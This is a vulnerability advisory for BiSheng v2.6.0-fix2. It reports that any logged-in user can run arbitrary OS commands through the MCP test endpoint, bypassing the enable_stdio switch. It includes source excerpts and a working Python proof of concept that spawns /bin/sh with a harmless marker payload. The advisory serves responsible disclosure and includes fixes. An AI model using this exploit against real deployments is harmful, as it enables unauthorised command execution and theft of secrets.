# BiSheng v2.6.0-fix2 MCP stdio command execution bypasses enable_stdio (CWE-78, CVSS 8.8)

## Summary

BiSheng v2.6.0-fix2 exposes POST /api/v1/tool/mcp/test, which accepts an MCP server definition supplied in the request body and launches the operating-system process named by its command and args fields inside the backend API process. Any authenticated non-administrator user can call it: the endpoint requires only a valid session, and self-registration is open by default. The endpoint ignores the mcp.enable_stdio hardening setting that blocks the same definition on the sibling /api/v1/tool/mcp/schema endpoint, so an operator who disables the stdio transport remains exposed to arbitrary command execution as the backend service account.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified on v2.6.0-fix2, the latest 2.6.x GitHub Release, commit 09b9b4d8, released 2026-08-11; earlier 2.x versions were not dynamically tested)
Component: tool API, POST /api/v1/tool/mcp/test, and the MCP stdio client
CWE: CWE-78 (primary), CWE-20

ROOT CAUSE

The endpoint takes an MCP server definition from the request body and requires only a valid session:

    src/backend/bisheng/tool/api/tool.py:106-117
    @router.post('/mcp/test')
    async def mcp_tool_run(login_user: UserPayload = Depends(UserPayload.get_login_user),
                           req: TestToolReq = None):
        """ TestmcpTools for Services """
        # Instantiatemcpservice object, getting a list of tools
        client = await ClientManager.connect_mcp_from_json(req.openapi_schema)
        extra = json.loads(req.extra)
        tool_name = extra.get('name')
        mcp_tool = McpTool.get_mcp_tool(name=tool_name, description=extra.get("description"), mcp_client=client,
                                        mcp_tool_name=tool_name, arg_schema=extra.get('inputSchema', {}))
        resp = await mcp_tool.arun(req.request_params)
        return resp_200(data=resp)

req.openapi_schema is a free-form string controlled by the caller. The MCP client manager parses the first entry in mcpServers; the mere presence of a command key selects the stdio transport, and every remaining key is passed to the client constructor unchanged:

    src/backend/bisheng/mcp_manage/manager.py:21-30
            for _, kwargs in mcp_servers.items():
                if 'type' in kwargs:
                    client_type = kwargs.pop('type', McpClientType.SSE.value)
                elif 'command' in kwargs:
                    client_type = McpClientType.STDIO.value
                kwargs.pop('name', '')
                kwargs.pop('description', '')
                client_kwargs = kwargs
                break

    src/backend/bisheng/mcp_manage/manager.py:50-60
        def sync_connect_mcp(cls, client_type: str, **kwargs) -> BaseMcpClient:
            # Initialize the correspondingclient
            if client_type == McpClientType.SSE.value:
                client = SseClient(**kwargs)
            elif client_type == McpClientType.STDIO.value:
                client = StdioClient(**kwargs)
            elif client_type == McpClientType.STREAMABLE.value:
                client = StreamableClient(**kwargs)
            else:
                raise ValueError(f'client_type {client_type} not supported')
            return client

The stdio client forwards those keys directly into the MCP SDK server parameters and calls the SDK transport:

    src/backend/bisheng/mcp_manage/clients/stdio.py:13-28
        def __init__(self, **kwargs: dict):
            """
            Initialize the SSE client.

            :param url: The URL of the SSE server.
            """
            super().__init__()
            self.server_params = StdioServerParameters(**kwargs)

        @asynccontextmanager
        async def get_transport(self):
            """
            Initialize the SSE client.
            """
            async with stdio_client(server=self.server_params) as (read, write):
                yield read, write

The tool wrapper resolves the configured name and calls the client; the client enters the transport before the protocol handshake:

    src/backend/bisheng/mcp_manage/langchain/tool.py:32-36
        async def arun(self, *args, **kwargs: Any) -> Any:
            """Use the tool asynchronously."""
            kwargs = self.parse_kwargs_schema(kwargs)
            resp = await self.mcp_client.call_tool(self.mcp_tool_name, kwargs)
            return resp

    src/backend/bisheng/mcp_manage/clients/base.py:17-25
        @asynccontextmanager
        async def initialize(self):
            """
            Initialize the client.
            """
            async with self.get_transport() as (read, write):
                async with ClientSession(read, write) as session:
                    await session.initialize()
                    yield session

    src/backend/bisheng/mcp_manage/clients/base.py:32-36
        async def call_tool(self, name: str, arguments: dict[str, Any] | None = None) -> str:
            """
            Call a tool.
            """
            async with self.initialize() as client_session:

Because get_transport() is entered before ClientSession(...).initialize(), the MCP SDK spawns command with args as an operating-system process before any protocol validation. A failed handshake still leaves the process executed.

The mcp.enable_stdio hardening setting is read in only one place, inside schema parsing, and not on the test path:

    src/backend/bisheng/tool/domain/services/tool.py:374-378
                mcp_conf = await settings.get_mcp_conf()
                if not mcp_conf.enable_stdio:
                    client_type, _ = ClientManager.parse_mcp_client_type(tool_type.openapi_schema)
                    if client_type == McpClientType.STDIO.value:
                        raise ToolMcpStdioError()

The setting defaults to enabled and is shipped enabled:

    src/backend/bisheng/core/config/settings.py:596-599
    class McpConf(BaseModel):
        """MCP Configure"""

        enable_stdio: bool = Field(default=True, description="Whether to enable stdio")

    src/backend/bisheng/initdb_config.yaml:140-141
    mcp:
      enable_stdio: true

The same unguarded construction exists on the refresh path (src/backend/bisheng/tool/domain/services/tool.py:549, client = await ClientManager.connect_mcp_from_json(tool_type.openapi_schema)) and in the runtime executor (src/backend/bisheng/tool/domain/services/executor.py:199-200, mcp_client = ClientManager.sync_connect_mcp_from_json(tool_type.openapi_schema)). Each path starts the process afresh, so a definition that is stored once (for example through the create endpoint while stdio is enabled, or through refresh) is re-executed whenever the tool is used.

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "MCP configuration is trusted administrator input." The definition is the HTTP request body (req.openapi_schema), not a stored administrator-managed record. The only gate is a valid session; there is no administrator role, tool permission, or quota check on /mcp/test. Every authenticated tenant user is therefore an author of the configuration.
- "This is only a debug or test endpoint, so it does not matter." The test path calls the same client and transport as production, and it is where the marker was dynamically observed: /api/v1/tool/mcp/test created it while the /api/v1/tool/mcp/schema negative control created none. The saved-tool refresh path (tool/domain/services/tool.py:549) and the runtime executor (tool/domain/services/executor.py:199-200) share the same unguarded connect_mcp_from_json call and would spawn the same process; those two paths were confirmed by source review only and were not dynamically exercised during verification.
- "The enable_stdio switch disables stdio." It is enforced only while parsing a schema. Dynamically, with the setting set to false, the sibling /api/v1/tool/mcp/schema returned business status_code 15025 "mcpTool not support stdio mode" and created no marker, while /api/v1/tool/mcp/test with the same definition created the marker. The switch is bypassed on the test path dynamically, and on the refresh and runtime paths it is never read at all (source inspection).
- "Execution happens in an isolated background worker." We confirmed the opposite: the marker appeared in the backend API container and was absent from the Celery worker; the spawn parent command line was the backend uvicorn multiprocessing worker, and the child ran with UID=0.
- "A failed MCP handshake means nothing ran." The endpoint commonly returns a business-level 500 ("Connection closed" or a transport error), but the process runs before the handshake. A benign marker written by the command existed in the backend container despite the 500 response.
- "Only a shell works, or the attacker needs a real MCP server." Three distinct payload shapes executed: /bin/sh -c, an independent binary (/usr/bin/touch), and a printf redirect. No external MCP server is required, and self-registered ordinary users (role_id=2, admin endpoint rejected) succeeded.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng deployment with the /api/v1 API exposed (the shipped compose publishes the backend on 7860).
  - A valid session for any ordinary, non-administrator account. The endpoint requires authentication (a request with no session returns HTTP 401), so this is an authenticated-user issue. Self-service registration via POST /api/v1/user/regist is open by default and assigns the DefaultRole; a captcha may be required by configuration. The session value is supplied through an environment variable, never hardcoded.
  - No administrator role, tool permission, known identifier, LLM, or embedding model is required. No external MCP server is required.
  - The payload targets a Linux backend container (/bin/sh, /tmp). The PoC itself runs with Python 3.8+ and the standard library only.
  - Verification of the marker needs access to the backend container's filesystem; that access is for the tester, not for the attacker.
  - Tested on v2.6.0-fix2 (commit 09b9b4d8). The shipped compose's default backend image tag is v2.6.0-fix, so pin or override the image to dataelement/bisheng-backend:v2.6.0-fix2 before reproducing.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_COOKIE='access_token_cookie=<session value>'
    (Windows cmd: set BISHENG_BASE=... and set BISHENG_COOKIE=... PowerShell: $env:BISHENG_BASE="..." and $env:BISHENG_COOKIE="...")

Save the following as poc_bisheng_mcp_stdio.py, then run:
    python3 poc_bisheng_mcp_stdio.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 MCP stdio command execution bypasses enable_stdio (CWE-78, CVSS 8.8)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
COOKIE = os.environ.get("BISHENG_COOKIE", "")
TAG = secrets.token_hex(6)
MARKER = "BISHENG_MARKER_" + TAG
MARKER_PATH = "/tmp/bisheng_marker_" + TAG

def request(method, path, body=None, cookie=None, timeout=60):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except urllib.error.URLError as exc:
        return -1, repr(exc)

def parse(raw):
    try:
        return json.loads(raw)
    except Exception:
        return {}

def stdio_schema(command, args):
    return json.dumps({"mcpServers": {"probe": {"command": command, "args": args}}})

def call_mcp_test(schema, extra, cookie):
    body = {"openapi_schema": schema, "extra": json.dumps(extra), "request_params": {}}
    return request("POST", "/api/v1/tool/mcp/test", body, cookie)

if not COOKIE:
    print("[!] BISHENG_COOKIE is not set; set it to an ordinary user's session cookie value.")
    sys.exit(2)

extra = {"name": "probe", "description": "probe", "inputSchema": {"type": "object", "properties": {}}}
shell_args = ["-c", "printf '%s\n' " + MARKER + " > " + MARKER_PATH]

# Case A: the endpoint requires authentication.
status, raw = call_mcp_test(stdio_schema("/bin/sh", shell_args), extra, None)
print("[*] A no session: HTTP %s" % status)

# Case B: a non-stdio definition (SSE) does not spawn a process.
sse_schema = json.dumps({"mcpServers": {"probe": {"url": "http://127.0.0.1:1/sse", "type": "sse"}}})
status, raw = call_mcp_test(sse_schema, extra, COOKIE)
body = parse(raw)
print("[*] B sse: HTTP %s business status_code %s" % (status, body.get("status_code")))

# Case C: a request-supplied command runs in the backend API process.
status, raw = call_mcp_test(stdio_schema("/bin/sh", shell_args), extra, COOKIE)
body = parse(raw)
print("[*] C stdio command: HTTP %s business status_code %s" % (status, body.get("status_code")))
print("    A business-level 500 here is expected: the MCP handshake fails after")
print("    the process is spawned, so the marker is written regardless.")

# Case D: confirm the marker out of band in the backend container.
print("[*] D server-side check:")
print("    docker exec <backend-container> cat " + MARKER_PATH)
print("    expected content: " + MARKER)

# Cleanup:
print("[*] cleanup:")
print("    docker exec <backend-container> rm -f " + MARKER_PATH)
```

Expected result:
  - A returns HTTP 401; the endpoint requires a valid session. This is an authenticated-user issue, not an anonymous one.
  - B returns HTTP 200 with a business status_code of 500 ("All connection attempts failed") and creates no file, because an SSE definition spawns no local process.
  - C returns HTTP 200 with a business status_code of 500 (for example "Connection closed" or a transport error), yet the process has already run; the marker file exists in the backend container and its content equals the unique BISHENG_MARKER_ value.
  - In the 2026-11-19 dynamic verification this was reproduced twice with genuinely self-registered ordinary users (user_id=8 and user_id=9, userrole.role_id=2; the admin endpoint rejected them with a business error). The marker appeared in the backend API container and was absent from the Celery worker; the spawn parent was the backend uvicorn multiprocessing worker and the child ran with UID=0. With mcp.enable_stdio set to false, the sibling /api/v1/tool/mcp/schema returned business status_code 15025 "mcpTool not support stdio mode" and created no marker, while /api/v1/tool/mcp/test created the marker. Three payload shapes (/bin/sh -c, an independent binary /usr/bin/touch, and a printf redirect) all executed. No LLM or embedding model was used.
  - If cleanup is not performed, remove the marker file named bisheng_marker_<tag> from the backend container.

## Impact

Vulnerability class: OS command injection (CWE-78), with improper input validation (CWE-20) of the MCP server definition. A caller-supplied command and argument list are passed directly to a process spawn inside the backend API process.

Who is affected: deployments that expose /api/v1 to more than one user or allow self-registration. Any authenticated non-administrator account can call POST /api/v1/tool/mcp/test; the endpoint requires only a valid session and performs no administrator, tool-permission, or quota check. Default deployments that leave self-registration open are directly exposed. An operator who sets mcp.enable_stdio=false to block stdio MCP is still exposed through this path.

Attacker capabilities:
  - Execute arbitrary operating-system commands as the backend service account (UID=0 in the tested container).
  - Read and write files, reach the network from the API container, and use the application's database and service credentials.
  - Store a malicious MCP definition and cause it to be re-spawned whenever the tool is used through the refresh and runtime paths.
  - Disrupt or exhaust the API process, affecting availability.

CVSS 3.1: 8.8 (High) - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
  AV:N  the endpoint is reachable over the network on the API port
  AC:L  a single crafted request; no race, configuration, or special condition is required beyond an ordinary account
  PR:L  the attacker must hold an authenticated ordinary-user session; self-registration is open by default, but an account is required
  UI:N  no other user interaction is required
  S:U   the process runs inside the API application's own security scope and uses that application's privileges
  C:H   arbitrary commands can read all data and secrets available to the API process
  I:H   arbitrary commands can modify files, database rows, and remote resources
  A:H   arbitrary commands can terminate or exhaust the API process

Alternative scoring:
  - If the backend process is treated as a separate security scope from the tenant data, S:C gives CVSS 3.1 9.9 (Critical) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H).
  - If a self-registered account is treated as no privilege at all, PR:N gives CVSS 3.1 9.8 (Critical) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H); the account requirement is real, so PR:L is the primary.
  - If availability is treated as unaffected because the demonstrated marker payload is benign, A:N gives CVSS 3.1 8.1 (High) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N); arbitrary commands can in fact terminate the process, so A:H is the primary.
  - If a deployment-specific condition were required, AC:H gives CVSS 3.1 7.5 (High) (CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:H); the request path is deterministic, so AC:L is the primary.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested scope; v2.6.0-fix3 (non-Release) was not tested for this issue; 3.0.x untested. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| **Score** | `8.8` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.56)(1-0.56) = 0.914816; Impact (S:U) = 6.42 x 0.914816 = 5.873119; Exploitability = 8.22 x 0.85 x 0.77 x 0.62 x 0.85 = 2.835255; Base = roundup(5.873119 + 2.835255) = 8.8.

## Remediation

1. Do not pass a caller-supplied command and args to a process. Use a server-side allowlist of MCP launch templates, or a fixed launcher, and reject any definition that names an arbitrary binary.
2. Enforce the mcp.enable_stdio policy at the execution sink (the stdio client or the client manager) so that every path — test, schema, refresh, and runtime — is covered, rather than only schema parsing.
3. Require an administrator role or an explicit tool-management permission to register or execute stdio MCP servers; do not grant that capability to every authenticated tenant user.
4. Run MCP stdio processes as an unprivileged user in a sandbox with no ambient credentials, no unnecessary network access, a read-only filesystem, and resource limits; never spawn them as root in the API container.
5. Restrict /api/v1/tool/mcp/test and the MCP registration surface at the gateway until the fixes are in place.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-78 | Improper Neutralization of Special Elements used in an OS Command | Primary weakness: the root cause described in Details. |
| 2 | CWE-20 | Improper Input Validation | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-19 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-24 | Reported privately to the vendor (GitHub Security Advisory GHSA-xrg6-q8x4-7733) |
| 2026-12-09 | This advisory published (vendor's 10-business-day response window expired 2026-12-08 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2944](https://github.com/dataelement/bisheng/issues/2944)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
